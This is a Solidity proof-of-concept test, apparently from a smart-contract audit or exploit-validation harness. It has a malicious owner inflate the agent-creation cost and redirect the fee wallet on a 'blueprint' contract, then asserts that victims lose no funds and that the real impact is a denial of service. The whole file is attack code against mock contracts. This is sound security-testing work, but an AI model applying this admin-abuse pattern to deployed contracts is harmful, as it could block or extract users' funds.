// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9004_L07_r3 is ExhibitHarness {
    address constant ATTACKER = address(0xA77AC);
    address constant VICTIM1 = address(0xB0B1);
    address constant VICTIM2 = address(0xB0B2);
    uint256 constant COST = 100e18;
    uint256 constant VICTIM_BALANCE = 1000e18;

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), COST);
        blueprint.transferOwnership(ATTACKER);

        mockToken.mint(VICTIM1, VICTIM_BALANCE);
        mockToken.mint(VICTIM2, VICTIM_BALANCE);

        // Exact-amount (non-unlimited) approvals: only the original expected cost.
        vm.prank(VICTIM1);
        mockToken.approve(address(blueprint), COST);
        vm.prank(VICTIM2);
        mockToken.approve(address(blueprint), COST);
    }

    function _data(bytes32 pid) private view returns (bytes memory) {
        return abi.encodeWithSelector(
            blueprint.createAgentWithToken.selector,
            pid,
            "base64Proposal",
            address(0),
            "https://server",
            address(mockToken)
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);
        _victim(VICTIM1);
        _victim(VICTIM2);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _setup();

        // Legitimate baseline: exact-allowance victim succeeds at the normal cost.
        bytes32 pid1 = keccak256("pid1");
        bytes memory data1 = _data(pid1);
        vm.startPrank(VICTIM1);
        bool okBefore = _probe("createAgentWithToken", address(blueprint), data1);
        vm.stopPrank();
        assertTrue(okBefore, "legit call should succeed");

        // Malicious owner inflates cost and redirects fee wallet.
        vm.startPrank(ATTACKER);
        blueprint.setCreateAgentTokenCost(address(mockToken), type(uint256).max / 2);
        blueprint.setFeeCollectionWalletAddress(ATTACKER);
        vm.stopPrank();

        // Fresh legitimate operation by a second exact-allowance victim now reverts:
        // the inflated cost exceeds the standing allowance, so no funds are swept.
        bytes32 pid2 = keccak256("pid2");
        bytes memory data2 = _data(pid2);
        vm.startPrank(VICTIM2);
        bool okAfter = _probe("createAgentWithToken", address(blueprint), data2);
        vm.stopPrank();
        assertFalse(okAfter, "inflated cost should make exact-allowance call revert");

        // Prove the claim's assumption (full balance sweep) is false: victim keeps funds,
        // attacker gains nothing. The real harm is a DoS of paid operations.
        assertEq(mockToken.balanceOf(VICTIM2), VICTIM_BALANCE, "victim2 funds must not be swept");
        assertEq(mockToken.balanceOf(ATTACKER), 0, "attacker must gain nothing");
        assertEq(mockToken.allowance(VICTIM2, address(blueprint)), COST, "allowance untouched");

        _impact("dos_blocked", 1);
        _impact("victim_loss", 0);
        _impact("attacker_gain", 0);
    }
}
